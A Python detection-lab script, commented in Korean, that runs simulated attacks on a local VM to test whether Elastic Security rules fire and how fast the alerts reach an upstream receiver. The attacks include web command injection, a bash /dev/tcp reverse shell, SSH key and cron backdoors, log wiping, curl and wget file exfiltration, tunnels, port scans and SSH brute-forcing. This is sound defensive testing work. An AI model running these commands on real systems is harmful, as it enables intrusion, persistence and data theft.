"""실험 012: Elastic Security 룰로 탐지한 것을 윗단까지 보내고, 걸린 시간과 빠진 알림을 확인하는 스크립트 (stdlib only).

사전 조건: python -I scripts/elastic_lab.py up (실험 008)

사용법
  python -I scripts/elastic_forward.py up       # 룰 적용(infra/elastic/rules.toml), 취약한 웹 앱과 전달 프로그램 기동
  python -I scripts/elastic_forward.py check    # 공격하고 윗단에 도착했는지, 몇 초 걸렸는지 확인
  python -I scripts/elastic_forward.py outage   # 윗단, 전달 프로그램, Kibana, Elasticsearch 를 멈췄다 켜고 빠지는 알림이 있는지 확인
  python -I scripts/elastic_forward.py cut      # VM 과 Elasticsearch 사이를 2분 30초 끊었다 잇고 확인
  python -I scripts/elastic_forward.py normal   # 평범한 관리 작업에 울리는 룰을 센다

윗단이 받은 알림 보기: docker logs -f otel-lab-elastic-upstream-1
내리기: python -I scripts/elastic_lab.py down
"""
from __future__ import annotations

import base64
import hashlib
import json
import random
import subprocess
import sys
import time
import tomllib
import urllib.request
import uuid
from collections import Counter
from datetime import datetime
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))  # -I 로 실행하면 같은 폴더를 찾지 못한다
import elastic_lab as lab  # noqa: E402
from ebpf_lab import ALERT_NET, ROOT, SSH, VM_COMPOSE, run, ssh  # noqa: E402

COMPOSE = [*lab.COMPOSE, "--profile", "forward"]
RULES = tomllib.loads((ROOT / "infra/elastic/rules.toml").read_text(encoding="utf-8"))
UPSTREAM = "http://localhost:8099"
API = "2023-10-31"
WEB = {"jar": 8480, "loader": 8481}  # 같은 앱을 실행 방법만 다르게 띄운다
# 앱은 앞의 둘이면 된다. 나머지는 OTel Java Agent 가 쓴다 (실험 016)
MODULES = "java.base,jdk.httpserver,java.instrument,java.logging,java.management,java.naming,java.net.http,java.sql,jdk.management,jdk.unsupported"


# ── 준비 ──
def api_key(variable: str, name: str, indices: list[dict]) -> None:
    """프로그램에 관리자 비밀번호를 주지 않는다. 필요한 색인만 쓸 수 있는 키를 만들어 .env 에 적는다."""
    env = lab.settings()
    if key := env.get(variable):
        req = urllib.request.Request(f"{lab.ES}/_security/_authenticate", headers={"Authorization": f"ApiKey {key}"})
        try:
            urllib.request.urlopen(req, timeout=10).close()
            return
        except urllib.error.HTTPError:
            pass  # Elastic 을 지우고 다시 만들면 예전 키는 쓸 수 없다
    env[variable] = lab.api("POST", f"{lab.ES}/_security/api_key", {"name": name, "role_descriptors": {name: {"indices": indices}}})["encoded"]
    lab.ENV_FILE.write_text("".join(f"{k}={v}\n" for k, v in env.items()), encoding="utf-8")


def forwarder_key() -> None:
    api_key("FORWARDER_API_KEY", "lab-forwarder", [
        {"names": [".alerts-security.alerts-*", "logs-*", ".kibana-event-log-*"], "privileges": ["read"]},
        {"names": ["lab-forwarder"], "privileges": ["read", "index", "create_index"]}])


def action_of(rule_id: str) -> str:
    return next((action for action, ids in RULES["actions"].items() if rule_id in ids), "review")


def tags_of(rule_id: str) -> list[str]:
    """전달 프로그램이 읽는 태그. 대응 구분(실험 014)과 접근 로그에서 요청을 찾을지(실험 015)."""
    return [f"action:{action_of(rule_id)}", *(["lookup:web"] if rule_id in RULES["web"]["lookup"] else [])]


def apply_rules() -> None:
    known = {*RULES["prebuilt"], lab.CUSTOM["rule_id"], *(x["rule_id"] for x in RULES["custom"])}
    if wrong := {x for ids in RULES["actions"].values() for x in ids} - known:
        raise SystemExit(f"rules.toml 의 [actions] 에 켜지 않은 룰이 있음: {wrong}")
    if wrong := set(RULES["web"]["lookup"]) - known:
        raise SystemExit(f"rules.toml 의 [web] 에 켜지 않은 룰이 있음: {wrong}")
    lab.install_rules(RULES["prebuilt"])
    url = f"{lab.KIBANA}/api/detection_engine/rules"

    def tune(rule_id: str) -> None:
        lab.api("PATCH", url, {"rule_id": rule_id, "interval": RULES["interval"], "max_signals": RULES["max_signals"], "enabled": True}, version=API)

    def put(rule: dict) -> None:
        body = {"type": "eql", "language": "eql", "from": "now-9m", **rule, "interval": RULES["interval"], "max_signals": RULES["max_signals"], "enabled": True, "tags": tags_of(rule["rule_id"])}
        exists = lab.api("GET", f"{url}?rule_id={rule['rule_id']}", version=API, ok=(404,))
        lab.api("PUT" if exists else "POST", url, body, version=API)

    lab.together([(tune, x) for x in RULES["prebuilt"]] + [(put, x) for x in (*RULES["custom"], lab.CUSTOM)])

    def label(rule: dict) -> None:
        tags = [*(x for x in rule["tags"] if not x.startswith(("action:", "lookup:"))), *tags_of(rule["rule_id"])]
        if tags != rule["tags"]:
            lab.api("PATCH", url, {"rule_id": rule["rule_id"], "tags": tags}, version=API)

    installed = lab.api("GET", f"{url}/_find?per_page=500", version=API)["data"]
    lab.together([(label, x) for x in installed])
    count = Counter(action_of(x["rule_id"]) for x in installed)
    print(f"대응: 차단 {count['block']}개, 확인 {count['review']}개, 기록 {count['log']}개", flush=True)
    print(f"룰: 기본 제공 {len(RULES['prebuilt'])}개, 직접 만든 것 {len(RULES['custom']) + 1}개, 주기 {RULES['interval']}", flush=True)


def tune_agent() -> None:
    """Elastic Defend 는 이벤트를 모아서 보낸다. 탐지가 늦어지지 않게 줄인다. (Agent 출력은 infra/elastic/kibana.yml 의 preset)"""
    url = f"{lab.KIBANA}/api/fleet/package_policies"
    policies = {x["package"]["name"]: x for x in lab.api("GET", f"{url}?perPage=50")["items"]}
    if "fim" not in policies:
        # backend 기본값(auto)은 누가 바꿨는지(프로세스, 사용자)를 남기지 않았다
        version = lab.api("GET", f"{lab.KIBANA}/api/fleet/epm/packages/fim")["item"]["version"]
        lab.api("POST", url, {"name": "fim", "policy_ids": [lab.POLICY], "package": {"name": "fim", "version": version},
                              "vars": {**RULES["fim"], "recursive": True, "backend": "ebpf"}, "inputs": {}})
        print("FIM 연동", version, "추가", flush=True)
    policy = policies["endpoint"]
    advanced = policy["inputs"][0]["config"]["policy"]["value"]["linux"].setdefault("advanced", {})
    want = {**advanced, "capture_env_vars": "LD_PRELOAD,LD_LIBRARY_PATH,APP_CHILD_ID",  # 앞의 둘은 기본값. 마지막은 앱이 띄운 프로세스를 찾는 번호 (실험 017)
            "elasticsearch": {"delay": 1},  # 기본 120초
            # 기본은 fork, exec, end 를 문서 하나로 묶는다. 시각이 하나만 남아서 순서를 보는 룰(리버스 셸)이 맞지 않는다
            "events": {"aggregate_process": False, "aggregate_network": False}}
    if advanced == want:
        return
    policy["inputs"][0]["config"]["policy"]["value"]["linux"]["advanced"] = want
    lab.api("PUT", f"{url}/{policy['id']}", {
        **{k: policy[k] for k in ("name", "namespace", "policy_id", "enabled", "version")},
        "package": {k: policy["package"][k] for k in ("name", "title", "version")},
        "inputs": [{k: v for k, v in policy["inputs"][0].items() if k in ("type", "enabled", "streams", "config", "policy_template")}]})
    print("Elastic Defend: 1초마다 보내기, 이벤트 묶기 끔, 앱이 붙인 번호 기록", flush=True)


def install_webapp() -> None:
    """JDK 이미지에서 컴파일하고 작은 JRE 와 함께 VM 에 넣는다. VM 에 Java 를 설치하지 않아도 된다."""
    source = (ROOT / "infra/elastic/webapp/lab/VulnApp.java").read_bytes()
    stamp = hashlib.sha256(source + MODULES.encode()).hexdigest()[:16]
    if ssh("cat /opt/lab-web/version", check=False) != stamp:
        src = f"{ROOT / 'infra/elastic/webapp'}:/src:ro"
        build = ("mkdir -p /o/classes && javac -d /o/classes $(find /src -name '*.java')"
                 " && jar --create --file /o/app.jar --main-class lab.VulnApp -C /o/classes ."
                 f" && jlink --add-modules {MODULES} --strip-debug --output /o/jre && tar -C /o -czf - app.jar jre")
        tar = subprocess.run(["docker", "run", "--rm", "-v", src, "--entrypoint", "sh", "eclipse-temurin:21-jdk", "-c", build],
                             capture_output=True, check=True).stdout
        subprocess.run([*VM_COMPOSE, "exec", "-T", "vm", *SSH, "-l", "appuser", "127.0.0.1",
                        f"sudo mkdir -p /opt/lab-web && sudo rm -rf /opt/lab-web/jre && sudo tar -xzf - -C /opt/lab-web && echo {stamp} | sudo tee /opt/lab-web/version"], input=tar, capture_output=True, check=True)
    args = {"jar": "-jar /opt/lab-web/app.jar", "loader": "-cp /opt/lab-web/app.jar org.springframework.boot.loader.launch.JarLauncher"}
    root("\n".join(
        f"printf '[Service]\\nUser=www-data\\nExecStart=/opt/lab-web/jre/bin/java -Xmx32m -Dport={port} {args[k]}\\n'"
        f" > /etc/systemd/system/lab-web-{k}.service" for k, port in WEB.items())
        + "\nsystemctl daemon-reload; systemctl restart lab-web-jar lab-web-loader")
    lab.wait("웹 앱", 30, lambda: ssh(" && ".join(f"curl -fsS 127.0.0.1:{p}/hello" for p in WEB.values()) + " && echo ok", check=False) == "ok")


def ssh_source_ip() -> None:
    """SSH 로그의 출발 IP 를 바로잡는 단계를 넣는다. @custom 은 Elastic 이 사용자에게 비워 둔 자리라 업데이트해도 남는다."""
    body = json.loads((ROOT / "infra/elastic/ssh-source-ip.json").read_text(encoding="utf-8"))
    lab.api("PUT", f"{lab.ES}/_ingest/pipeline/logs-system.auth@custom", body)


def fix_state_index() -> None:
    """실험 012 에서 만든 색인은 알림 id 마다 필드가 늘어난다. 더 늘지 않게 바꾼다. 색인이 없으면 전달 프로그램이 만든다."""
    lab.api("PUT", f"{lab.ES}/lab-forwarder/_mapping", {"dynamic": False}, ok=(404,))


def up() -> None:
    forwarder_key()
    fix_state_index()
    ssh_source_ip()
    lab.together([(apply_rules,), (install_webapp,), (tune_agent,)])
    run([*COMPOSE, "up", "-d", "--force-recreate", "forwarder", "upstream"])  # 코드를 고쳐도 컨테이너는 그대로라 새로 띄워야 반영된다
    mode("ok")
    lab.wait("전달 프로그램 (생존 신호)", 60, lambda: any(x["type"] == "heartbeat" for x in received()))


# ── 도구 ──
def root(script: str) -> str:
    """VM 에서 root 로 실행한다. Windows 의 줄바꿈과 따옴표 문제를 피하려고 base64 로 보낸다."""
    return ssh(f"echo {base64.b64encode(script.encode()).decode()} | base64 -d | sudo bash")


def mode(name: str) -> None:
    lab.wait("윗단", 20, lambda: urllib.request.urlopen(urllib.request.Request(f"{UPSTREAM}/mode/{name}", method="PUT"), timeout=3).close() is None)


def received(since: float = 0, url: str = UPSTREAM) -> list[dict]:
    with urllib.request.urlopen(f"{url}/received?since={since}", timeout=20) as r:
        return json.loads(r.read())


def sync_clock() -> float:
    """VM 시계를 맞추고, 남은 차이(VM - PC)를 잰다. 왕복이 가장 짧았던 값을 쓴다."""
    if abs(float(ssh("date +%s.%N")) - time.time()) > 30:  # PC 가 절전했다 깨면 VM 시계만 늦는다. 평소에는 VM 이 NTP 로 맞춘다
        ssh(f"sudo date -u -s @{time.time():.3f}")
    probe = "for i in 1 2 3 4 5; do a=$(date +%s.%N); v=$(" + " ".join(SSH) + " appuser@127.0.0.1 date +%s.%N); b=$(date +%s.%N); echo $a $v $b; done"
    rows = [tuple(map(float, x.split())) for x in run([*VM_COMPOSE, "exec", "-T", "vm", "bash", "-c", probe]).splitlines() if len(x.split()) == 3]
    a, v, b = min(rows, key=lambda x: x[2] - x[0])
    print(f"VM 시계 차이 {v - (a + b) / 2:+.2f}초 (오차 ±{(b - a) / 2:.2f}초)", flush=True)
    return v - (a + b) / 2


def rule_name(rule_id: str) -> str:
    own = {x["rule_id"]: x["name"].split("] ")[-1] + " ★" for x in (*RULES["custom"], lab.CUSTOM)}
    return RULES["prebuilt"].get(rule_id) or own.get(rule_id, rule_id)


# ── 공격 ──
JAVA, KEYS, APPEND, FAIL_OK = "lab-java-shell", "lab-authorized-keys", "lab-system-file-append", lab.CUSTOM["rule_id"]
NEW_IP = "5c495612-9992-49a7-afe3-0f647671fb60"
MANY_FAILS = "lab-ssh-many-fails"
# 처음 실행해서 확인한 결과. 달라지면 실패로 본다
EXPECT = {
    "W1": {JAVA},  # 기본 룰은 java -jar 로 띄운 앱을 웹 서버로 알아보지 못한다
    "W2": {JAVA, "6148b9f5-5b12-4704-9ef7-f4b4c5dd9bb5"},
    "W3": {JAVA, "2138bb70-5a5e-42fd-be5e-b38edf6a6777"},
    "P1": {KEYS}, "P2": {KEYS},
    "P3": {"17b0a495-4d9f-414c-8ad0-92f018b8e001"},
    "P4": {"ff10d4d8-fea7-422d-afb1-e5a2702369a9"},
    "P5": {"931e25a5-0f5e-4ae0-ba0d-9e94eff7e3a4"},
    "P6": {"43d6ec12-2b1c-47b5-8f35-e9de65551d3b"},
    "P7": {"8a1b0278-0f9a-487d-96bd-d4833298e87a"},
    "P8": {APPEND},
    "D1": {"aa895aea-b69c-4411-b110-8d7599634b30"},
    "D2": {"367409cf-6353-4319-9247-b8ef94e13888", "7bcbb3ac-e533-41ad-a612-d6c3bf666aba"},
    "S1": {FAIL_OK, NEW_IP},
    "E1": {"be70614d-4295-473c-a953-582aef41c865"},
    "E2": {"8d8c0b55-ef27-4c20-959f-fa8dd3ac25e6"},
    "K1": {"2339f03c-f53f-40fa-834b-40c5983fc41f", "d54b649d-46d0-4b4c-a9a7-1bc9fc458d3c"},
    "T1": {"6ee947e9-de7e-4281-a55d-09289bdf947e"},
    "T2": {"3f12325a-4cc6-410b-8d4c-9fbbeb744cfd"},
    "N1": {"lab-port-scan"}, "N2": {"lab-subnet-scan"},
    "X1": {MANY_FAILS, "fa210b61-b627-4e5e-86f4-17e8270656ab"},
    "X2": {MANY_FAILS},  # 기본 룰은 계정별로 세어서 놓친다
    "X3": {FAIL_OK, NEW_IP, MANY_FAILS, "8cb84371-d053-4f4f-bce0-c74990e28f28"},
    "X4": {FAIL_OK, NEW_IP}, "X5": {FAIL_OK, NEW_IP}, "X6": {MANY_FAILS},
    "S2": {FAIL_OK, NEW_IP, MANY_FAILS, "8cb84371-d053-4f4f-bce0-c74990e28f28", "1c27fa22-7727-4dd3-81c0-de6da5555feb"},
}
# 공격마다 윗단에 가야 하는 가장 센 대응. 없는 것은 모두 review
LEVEL = {"log": 0, "review": 1, "block": 2}
ACTION = {**dict.fromkeys(("X1", "X2", "X3", "X6"), "block"), **dict.fromkeys(("P3", "P4", "P7", "E1", "E2", "K1"), "log")}
# 자동 차단은 잘못되면 서비스가 끊긴다. 애매한 것이 모두 review 로 내려가는지 전달 프로그램 안에서 확인한다
DECIDE = """
import forward
block, no = ["OS: Linux", "action:block"], ("review", None)
cases = [(block, ["8.8.8.8"], ("block", "8.8.8.8")), (block, [], no), (block, ["8.8.8.8", "9.9.9.9"], no), (block, ["10.1.2.3"], no),
         (block, ["::ffff:10.1.2.3"], no), (block, ["127.0.0.1"], no), (block, ["fe80::1"], no), (block, ["-"], no), ([], ["8.8.8.8"], no),
         (["action:blok"], ["8.8.8.8"], no), (["action:review"], ["8.8.8.8"], no), (["action:log"], ["8.8.8.8"], ("log", None))]
bad = [(t, i, r) for t, i, want in cases for r in [forward.decide(t, i)] if (r["action"], r["block_ip"]) != want]
print("대응 결정", len(cases), "가지:", "모두 맞음" if not bad else bad)
raise SystemExit(bool(bad))
"""
# 비밀번호를 틀린 횟수. 이만큼 들어가지 않았으면 룰이 아니라 시험이 잘못된 것이다
TRIES = {"S2": 72, "X1": 72, "X2": 24, "X3": 54, "X4": 3, "X5": 9, "X6": 24}
FAKE_IP = "203.0.113.9"  # X6 이 대신 막히게 하려는 IP. 문서용 주소라 실제로는 쓰이지 않는다
# 울릴 때도 있고 아닐 때도 있는 룰. 접속과 자식 프로세스 생성의 순서를 보는데 둘이 몇 ms 차이라 기록 순서가 매번 다르다
SOMETIMES = {"W3": {"48b3d2e3-f4e8-41e6-95e6-9b2091228db3"}}


def check() -> int:
    mark = f"lab{uuid.uuid4().hex[:6]}"
    print(run([*COMPOSE, "exec", "-T", "-w", "/app", "forwarder", "python", "-B", "-c", DECIDE]), flush=True)
    offset, start = sync_clock(), time.time()
    vm = run([*VM_COMPOSE, "ps", "-q", "vm"])
    upstream_ip = run(["docker", "inspect", "-f", '{{(index .NetworkSettings.Networks "otel-lab_default").IPAddress}}', run([*COMPOSE, "ps", "-q", "upstream"])])
    # X 는 외부 IP 에서 온 공격이다. 공인 IP 대역을 쓰지만 --internal 네트워크라서 밖으로 나가지 않는다
    ips = {k: f"{net}.{random.randint(1, 254)}.{random.randint(2, 254)}" for k, net in (("S1", "10.213"), ("S2", "10.213"), *((x, "11.213") for x in ("X1", "X2", "X3", "X4", "X5", "X6")))}
    nets = {"S": (ALERT_NET, "10.213.0.0/16"), "X": (f"{ALERT_NET}-ext", "11.213.0.0/16")}

    def web(kind: str, cmd: str) -> str:
        return f"curl -fsS -G 127.0.0.1:{WEB[kind]}/run --data-urlencode {json.dumps(cmd)} -o /dev/null"

    # (이름, 명령, 알림에서 찾을 글자)
    attacks = {
        "W1": ("웹 앱(java -jar)이 셸 실행", web("jar", f"whoami; cat /etc/passwd > /tmp/{mark}-jar"), f"{mark}-jar"),
        "W2": ("같은 앱을 JarLauncher 로 띄움", web("loader", f"whoami; cat /etc/passwd > /tmp/{mark}-loader"), f"{mark}-loader"),
        "W3": ("웹 앱에서 리버스 셸", web("jar", f"bash -c 'bash -i >& /dev/tcp/{upstream_ip}/4444 0>&1' {mark}-rev"), "bash"),
        "P1": ("있던 authorized_keys 에 덧붙이기", f"echo ssh-ed25519 AAAA-lab >> /home/{mark}/.ssh/authorized_keys", f"/home/{mark}/.ssh"),
        "P2": ("같은 방법으로 다른 계정에도", f"echo ssh-ed25519 AAAA-lab >> /home/{mark}b/.ssh/authorized_keys", f"/home/{mark}b/.ssh"),
        "P3": ("systemd 서비스 등록", f"printf '[Service]\\nExecStart=/bin/true\\n' > /etc/systemd/system/{mark}.service", f"{mark}.service"),
        "P4": ("cron 등록", f"echo '# lab' > /etc/cron.d/{mark}", f"/etc/cron.d/{mark}"),
        "P5": ("sudoers 파일 추가", f"echo '# lab' > /etc/sudoers.d/{mark}", f"/etc/sudoers.d/{mark}"),
        "P6": ("계정을 sudo 그룹에 추가", f"usermod -aG sudo {mark}", f"sudo {mark}"),
        "P7": ("SUID 비트 설정", f"cp /bin/true /tmp/{mark}-suid; chmod u+s /tmp/{mark}-suid", f"{mark}-suid"),
        "P8": ("있던 /etc/crontab 에 덧붙이기", f"cp -p /etc/crontab /root/{mark}.crontab; echo '# {mark}' >> /etc/crontab", "/etc/crontab"),
        "D1": ("시스템 로그 삭제", "touch /var/log/faillog; rm -f /var/log/faillog", "/var/log/faillog"),
        "D2": ("명령 기록 삭제", f"touch /home/{mark}/.bash_history; rm -f /home/{mark}/.bash_history", f"/home/{mark}/.bash_history"),
        # 받는 쪽 포트는 닫혀 있다. 실제로 나가는 자료는 없다
        "E1": ("curl 로 파일 내보내기", f"curl -s -m 3 -T /tmp/{mark}-data http://{upstream_ip}:4445/{mark}-curl", f"{mark}-curl"),
        "E2": ("wget 으로 파일 내보내기", f"wget -q -T 3 -t 1 -O /dev/null --post-file=/tmp/{mark}-data http://{upstream_ip}:4445/{mark}-wget", f"{mark}-wget"),
        "K1": ("/tmp 의 커널 모듈 올리기", f"zstd -dqf $(modinfo -n dummy) -o /tmp/{mark}-mod.ko; insmod /tmp/{mark}-mod.ko; rmmod dummy", f"{mark}-mod.ko"),
        "T1": ("SSH 로 거꾸로 터널 열기", f"ssh -o BatchMode=yes -o ConnectTimeout=2 -N -R 18080:127.0.0.1:80 {mark}@{upstream_ip}", f"{mark}@"),
        # Chisel 을 이름을 바꿔서 쓰는 것을 흉내 낸다. 인자와 접속하는 동작만 같다
        "T2": ("이름을 바꾼 Chisel 터널", f"cp /bin/bash /tmp/{mark}-tun; /tmp/{mark}-tun -c 'exec 3<>/dev/tcp/{upstream_ip}/4445' client {upstream_ip}:4445 R:socks", f"{mark}-tun"),
        "N1": ("한 서버의 포트 150개 훑기", f"cp /usr/bin/nc.openbsd /tmp/{mark}-port; /tmp/{mark}-port -z -w1 {upstream_ip} 1-150", f"{mark}-port"),
        "N2": ("내부 주소 30개의 22번 포트 훑기", f"cp /usr/bin/nc.openbsd /tmp/{mark}-net; for i in $(seq 1 30); do /tmp/{mark}-net -z -w1 10.213.77.$i 22 & done; wait", f"{mark}-net"),
    }
    password_on = lab.PASSWORD_ON
    setup = "".join(f"useradd -m {u}; install -d -o {u} /home/{u}/.ssh; echo '# old' > /home/{u}/.ssh/authorized_keys; " for u in (mark, f"{mark}b"))
    for net, subnet in nets.values():
        run(["docker", "network", "create", "--internal", "--subnet", subnet, net], check=False)
        run(["docker", "network", "connect", "--alias", "alert-vm", net, vm], check=False)
    base = " ".join(SSH)
    base = base.replace("ConnectTimeout=3", "ConnectTimeout=20")  # PC 가 바쁘면 3초 안에 붙지 못해 공격이 들어가지 않는다
    assert "ConnectTimeout=20" in base
    login = f"{base} -o BatchMode=yes appuser@alert-vm true"
    guess = (f"{base} -o PubkeyAuthentication=no -o PreferredAuthentications=password -o NumberOfPasswordPrompts=6 appuser@alert-vm true")
    plans = {"S1": ("3번 실패한 뒤 SSH 성공", "; ".join([f"{base} -o BatchMode=yes nobody-{mark}@alert-vm true"] * 3 + [login])),
             "S2": ("비밀번호 72번 틀린 뒤 성공", " & ".join([guess] * 12) + f" & wait; {login}"),
             "X1": ("외부 IP 가 한 계정으로 72번 실패", " & ".join([guess] * 12) + " & wait"),
             "X2": ("외부 IP 가 계정 24개를 바꿔 가며 실패", f"for i in $(seq 1 24); do {guess.replace('Prompts=6 appuser@', f'Prompts=1 {mark}-$i@')} & done; wait"),
             # 접속 6개(36번)로는 25번 틀리는 데 13.5~15.1초가 걸려 기본 룰의 15초 기준에 걸쳤다. 60번을 넘기면 다른 룰도 울린다
             "X3": ("외부 IP 가 54번 틀린 뒤 성공", " & ".join([guess] * 9) + f" & wait; {login}"),
             "X4": ("외부 IP 가 3번 틀린 뒤 성공 (직원의 실수일 수 있음)", f"{guess.replace('Prompts=6', 'Prompts=3')}; {login}"),
             # 없는 계정은 한 번 틀릴 때 기록이 더 남는다("Invalid user" 와 "Failed password"). 9번 틀리면 12건이다
             "X5": ("외부 IP 가 계정 이름을 잘못 쳐서 9번 틀린 뒤 성공 (직원의 실수일 수 있음)", "; ".join([guess.replace("Prompts=6 appuser@", f"Prompts=3 {mark}-typo@")] * 3) + f"; {login}"),
             # 계정 이름은 공격자가 정하고 로그에 그대로 찍힌다. 그대로 믿으면 공격자가 남의 IP 를 막게 만들 수 있다
             "X6": ("외부 IP 가 계정 이름에 남의 IP 를 넣어 24번 실패", f"""for i in $(seq 1 24); do {guess.replace("Prompts=6 appuser@alert-vm", f"Prompts=1 -l '{mark} from {FAKE_IP} port 22 ssh2' alert-vm")} & done; wait""")}
    done: dict[str, float] = {}
    begun: dict[str, float] = {}

    def client(name: str) -> None:
        # server_side 가 먼저 접속하게 하고, 나머지도 4초씩 벌린다. SSH 접속이 몰리면 공격도 관리용 접속도 들어가지 못한다
        time.sleep(3 + 4 * sorted(plans, key=lambda k: k != "X5").index(name))  # 가장 오래 걸리는 X5 부터
        begun[name] = time.time()
        run(["docker", "run", "--rm", "--init", "--network", nets[name[0]][0], "--ip", ips[name], "-v", "otel-lab-ebpf-vm_keys:/keys:ro",
             "-e", "SSH_ASKPASS=/bin/echo", "-e", "SSH_ASKPASS_REQUIRE=force", "--entrypoint", "bash", "otel-lab/ebpf-vm", "-c", plans[name][1]], check=False)
        done[name] = time.time()

    def server_side() -> None:
        # 1초 간격으로 하나씩. 공격 직전의 시각을 VM 이 직접 찍는다
        out = root("\n".join(f"echo @@ {k} $(date +%s.%N); {{ {v[1]}; }} >/dev/null 2>&1; sleep 1" for k, v in attacks.items()))
        done.update({x.split()[1]: float(x.split()[2]) - offset for x in out.splitlines() if x.startswith("@@ ")})

    try:
        root(f"{setup} echo lab > /tmp/{mark}-data")
        time.sleep(12)  # 준비 작업이 만든 알림이 먼저 지나가게 한다
        start = time.time()
        run([*COMPOSE, "exec", "-d", "upstream", "sh", "-c", "echo exit | timeout 40 nc -l -p 4444"])  # 리버스 셸을 받는 쪽
        root(f"printf 'PasswordAuthentication yes\\nMaxStartups 100\\n' > {password_on}; systemctl reload ssh")
        lab.together([(server_side,), *((client, k) for k in plans)])
    finally:
        root(f"cat /root/{mark}.crontab > /etc/crontab && rm -f /root/{mark}.crontab; rm -f {password_on} /etc/systemd/system/{mark}.service /etc/cron.d/{mark} /etc/sudoers.d/{mark} /tmp/{mark}-*; systemctl reload ssh;"
             f" userdel -r {mark}; userdel -r {mark}b; true")
        for net, _ in nets.values():
            run(["docker", "network", "disconnect", net, vm], check=False)
            run(["docker", "network", "rm", net], check=False)

    needles = {**{k: v[2] for k, v in attacks.items()}, **ips}
    names = {**{k: v[0] for k, v in attacks.items()}, **{k: v[0] for k, v in plans.items()}}
    time.sleep(35)
    got = [x for x in received(start) if x["type"] == "alert"]

    def hits(k: str) -> list[dict]:
        text = lambda x: json.dumps({**x, "host": ""}, ensure_ascii=False)  # noqa: E731
        # 준비하면서 만든 파일의 알림을 공격으로 세지 않도록, 사건 시각이 공격 이후인 것만 센다. 준비는 12초 넘게 먼저 끝난다.
        # Elastic Defend 가 찍는 시각이 VM 시계보다 1~2초 이를 때가 있어서(PC 절전 뒤로 추정) 여유를 둔다
        happened = lambda x: datetime.fromisoformat(x["event_time"]).timestamp() - offset  # noqa: E731
        if k in ips:  # 글자로 찾으면 11.213.18.7 이 11.213.18.71 에도 맞는다
            return [x for x in got if x["source_ip"] == ips[k]]
        return [x for x in got if needles[k] in text(x) and happened(x) > done[k] - 5 and (k != "W3" or "리버스" in rule_name(x["rule_id"]) or f"{mark}-rev" in text(x))]

    good, delays, blocked = True, [], []
    # 접속마다 "Invalid user"(없는 계정)와 "Failed password" 가 남는다. 비밀번호를 보내기 전에 끊긴 접속도 닿은 것으로 센다
    lines = root("journalctl -u ssh --since -10min --no-pager -o cat | grep -E '^(Failed password|Invalid user) ' || true").splitlines()
    kinds = [Counter(x.split(" from ")[-1].split()[0] for x in lines if x.startswith(w)) for w in ("Failed", "Invalid")]
    tried = {ip: max(c[ip] for c in kinds) for ip in ips.values()}
    if short := {k: f"{tried[ips[k]]}/{n}" for k, n in TRIES.items() if tried[ips[k]] != n}:
        good = False
        print("공격이 다 들어가지 않음. 이 줄의 결과는 룰의 잘못이 아닐 수 있다:", short)
    print(f"marker={mark}, 윗단이 받은 알림 {len(got)}건 (서로 다른 id {len({x['id'] for x in got})}개)")
    print("| # | 공격 | 윗단에 도착한 룰 (★ 직접 만든 룰) | 대응 | 첫 도착까지 | 전과 같음 |\n|---|---|---|---|---|---|")
    for k in names:
        found = hits(k)
        rules = {x["rule_id"] for x in found}
        delay = min((x["at"] for x in found), default=0) - done[k]
        during = found and delay < 0  # 비밀번호를 계속 틀리는 공격은 끝나기 전에 울린다
        if found and not during:
            delays.append(delay)
        action = max((x["action"] for x in found), key=LEVEL.get, default="-")
        blocks = [x for x in found if x["action"] == "block"]
        ok = (rules - SOMETIMES.get(k, set()) == EXPECT[k] and action == ACTION.get(k, "review") and {x["block_ip"] for x in blocks} <= {ips.get(k)})
        if blocks:
            blocked.append(f"{k} {min(x['at'] for x in blocks) - begun[k]:.1f}초 (공격은 {done[k] - begun[k]:.1f}초 동안)")
        good &= ok
        print(f"| {k} | {names[k]} | {', '.join(sorted(map(rule_name, rules))) or '**없음**'} | {action} | {'공격 중' if during else f'{delay:.1f}초' if found else '-'} | {'✅' if ok else '❌'} |")
    delays.sort()
    if delays:
        print(f"도착까지 최소 {delays[0]:.1f}초, 중앙 {delays[len(delays) // 2]:.1f}초, 최대 {delays[-1]:.1f}초")
    print("공격 시작부터 차단 요청까지:", ", ".join(blocked))
    count = Counter(x["action"] for x in got)
    print(f"알림 {len(got)}건 = 차단 {count['block']} + 확인 {count['review']} + 기록 {count['log']}. 차단을 요청한 IP {sorted({x['block_ip'] for x in got if x['block_ip']})}")
    good &= {x["block_ip"] for x in got if x["block_ip"]} == {ips[k] for k in ips if ACTION.get(k) == "block"}
    load(start)
    return 0 if good else 1


def load(since: float) -> None:
    """룰이 제때 돌았는지. 예정보다 늦게 시작한 시간(schedule_delay)이 커지면 룰이 너무 많은 것이다."""
    body = {"size": 0, "query": {"bool": {"filter": [
        {"range": {"@timestamp": {"gte": int(since * 1000), "format": "epoch_millis"}}},
        {"term": {"event.provider": "alerting"}}, {"term": {"event.action": "execute"}}]}},
        "aggs": {"delay": {"percentiles": {"field": "kibana.task.schedule_delay", "percents": [50, 95, 100]}},
                 "took": {"percentiles": {"field": "event.duration", "percents": [50, 95, 100]}},
                 "bad": {"filter": {"bool": {"must_not": {"term": {"event.outcome": "success"}}}}}}}
    r = lab.api("POST", f"{lab.ES}/.kibana-event-log-*/_search", body)
    sec = lambda x: " / ".join(f"{(v or 0) / 1e9:.1f}" for v in r["aggregations"][x]["values"].values())  # noqa: E731
    span = time.time() - since
    print(f"룰 실행 {r['hits']['total']['value']}번 ({r['hits']['total']['value'] / span:.1f}번/초), 실패 {r['aggregations']['bad']['doc_count']}번,"
          f" 시작 지연 {sec('delay')}초, 실행 시간 {sec('took')}초 (중앙 / 95% / 최대)")


# ── 장애 ──
def alerts_for(needle: str) -> list[dict]:
    return [x for x in received() if x["type"] == "alert" and needle in json.dumps(x)]


def report(rows: list[tuple]) -> int:
    print("| # | 멈춘 것 | 멈춘 동안 도착 | 되살린 뒤 도착 | 받은 횟수 / 서로 다른 알림 | 생존 신호 | |\n|---|---|---|---|---|---|---|")
    for key, title, early, delay, n, unique, beat, ok in rows:
        print(f"| {key} | {title} | {early}건 | {f'{delay:.0f}초 뒤' if delay is not None else '이미 도착' if early else '**안 옴**'} | {n} / {unique} | {beat} | {'✅' if ok else '❌'} |")
    return 0 if all(r[-1] for r in rows) else 1


def broken(key: str, title: str, stop, heal, hold: float, *, attack, needle: str, expect_beat: bool = False, repeats: bool = False, during: bool = False, wait: float = 60) -> tuple:
